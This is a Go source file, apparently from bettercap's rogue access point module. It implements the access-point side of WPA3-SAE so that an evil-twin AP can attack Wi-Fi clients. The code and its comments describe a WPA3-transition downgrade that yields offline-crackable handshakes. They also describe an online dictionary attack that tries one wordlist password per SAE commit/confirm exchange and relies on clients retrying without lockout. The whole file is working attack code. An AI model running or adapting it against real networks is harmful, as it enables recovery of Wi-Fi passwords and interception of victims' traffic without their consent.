package rogue

import (
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// WPA3 (SAE) support, the AP side. Two honest attack vectors:
//
//   - transition downgrade: networks saved as WPA3-transition match a
//     WPA2-only twin and hand us an offline-crackable M2 (Dragonblood), which
//     is what the beacon learning does by mapping transition networks to the
//     WPA2 persona.
//   - online dictionary attack against the client: the client's confirm
//     proves knowledge of the PWE, so each commit/confirm exchange verifies
//     exactly one password guess. Clients retry forever (SAE failures never
//     trigger wrong-password lockouts) and no real AP sees the attempts.
//     Driven by wifi.rogue.wpa3.wordlist.
//
// A wrong-password SAE exchange is deliberately NOT recorded as "capture":
// with the peer's rand protected by the discrete log, such transcripts are
// not offline-crackable — that resistance is SAE's design goal.

// saeRSNIE returns the RSN information element for WPA3 personas: CCMP with
// the SAE AKM (wpa3-only) or SAE+PSK AKMs (transition). MFPC (0x0040) is
// advertised: WPA3-only clients typically have PMF-required profiles and
// skip twins without it; message 3 carries the IGTK KDE in that case.
func saeRSNIE(enc Encryption) []byte {
	if enc == EncryptionWPA3Only {
		return []byte{
			0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
			0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x08, 0x80, 0x00,
		}
	}
	return []byte{
		0x30, 0x18, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
		0x00, 0x0f, 0xac, 0x04, 0x02, 0x00, 0x00, 0x0f, 0xac, 0x08,
		0x00, 0x0f, 0xac, 0x02, 0x00, 0x00,
	}
}

// handleSAEAuth processes SAE authentication frames (algorithm 3) from
// clients: transaction 1 carries the commit, transaction 2 the confirm.
func (ap *RogueAP) handleSAEAuth(pkt gopacket.Packet, dot11 *layers.Dot11) {
	from := dot11.Address2
	// the parser was written for the client side (Address1==staMac,
	// Address2==apMac); for client→AP frames the roles are reversed
	ok, af := packets.Dot11ParseAuthFrame(pkt, dot11, from, ap.cfg.BSSID)
	if !ok {
		return
	}
	if !ap.cfg.Filter.allowMAC(from.String()) {
		return
	}

	switch af.Transaction {
	case 1: // commit
		ap.mu.Lock()
		cl := ap.clientLocked(from)
		if cl.sae != nil && !cl.saeDone {
			// retransmission of the in-flight attempt: resend our commit
			body := cl.sae.CommitBody()
			ap.mu.Unlock()
			if err, raw := packets.NewDot11SAEAuth(ap.cfg.BSSID, from, 1, layers.Dot11StatusSuccess, body, ap.nextSeq()); err == nil {
				ap.deliverToClient(from, raw)
			}
			return
		}

		// new attempt: the configured password, or the next wordlist entry
		password := ap.cfg.Password
		if len(ap.cfg.SAEPasswords) > 0 {
			if cl.saeTried >= len(ap.cfg.SAEPasswords) {
				// wordlist exhausted for this client: keep answering with the
				// last entry so the exchange still completes mechanically
				password = ap.cfg.SAEPasswords[len(ap.cfg.SAEPasswords)-1]
			} else {
				password = ap.cfg.SAEPasswords[cl.saeTried]
			}
			cl.saeTried++
		}

		srv, err := wpa.NewSAEServer(password, from, ap.cfg.BSSID)
		if err != nil {
			ap.mu.Unlock()
			ap.debug("sae: could not prepare commit for %s: %v", from, err)
			return
		}
		if err := srv.ProcessClientCommit(af.Body); err != nil {
			ap.mu.Unlock()
			ap.debug("sae: bad commit from %s: %v", from, err)
			return
		}
		cl.sae = srv
		cl.saePassword = password
		cl.saeDone = false
		cl.lastAct = time.Now()
		ap.mu.Unlock()

		ap.debug("sae: commit from %s, trying password #%d", from, cl.saeTried)
		if err, raw := packets.NewDot11SAEAuth(ap.cfg.BSSID, from, 1, layers.Dot11StatusSuccess, srv.CommitBody(), ap.nextSeq()); err != nil {
			ap.debug("sae: could not build commit for %s: %v", from, err)
		} else {
			ap.deliverToClient(from, raw)
		}

	case 2: // confirm
		ap.mu.RLock()
		cl, found := ap.clients[from.String()]
		ap.mu.RUnlock()
		if !found || cl.sae == nil || cl.saeDone {
			return
		}
		valid := cl.sae.ProcessClientConfirm(af.Body)
		// always answer: with a mismatched guess the client rejects our
		// confirm and retries from a fresh commit, feeding the next attempt
		if err, raw := packets.NewDot11SAEAuth(ap.cfg.BSSID, from, 2, layers.Dot11StatusSuccess, cl.sae.ConfirmBody(), ap.nextSeq()); err != nil {
			ap.debug("sae: could not build confirm for %s: %v", from, err)
		} else {
			ap.deliverToClient(from, raw)
		}

		ap.mu.Lock()
		cl.saeDone = true
		cl.lastAct = time.Now()
		if valid {
			cl.auth = true
		}
		ap.mu.Unlock()

		if valid {
			ap.debug("sae: %s completed SAE (password match)", from)
			if ap.cfg.OnWPA3 != nil {
				ap.cfg.OnWPA3(from, cl.saePassword)
			}
		}
	}
}

// saeStart4Way starts the 4-way handshake with the SAE-derived PMK: the
// SHA-256 KDF and AES-CMAC MIC of the SAE AKM, optionally with the Transition
// Disable KDE in message 3.
func (ap *RogueAP) saeStart4Way(cl *clientState) {
	pmk := cl.sae.PMK()
	if pmk == nil {
		return
	}
	ap.wpa2Start4Way(cl, pmk, suiteSAE)
}
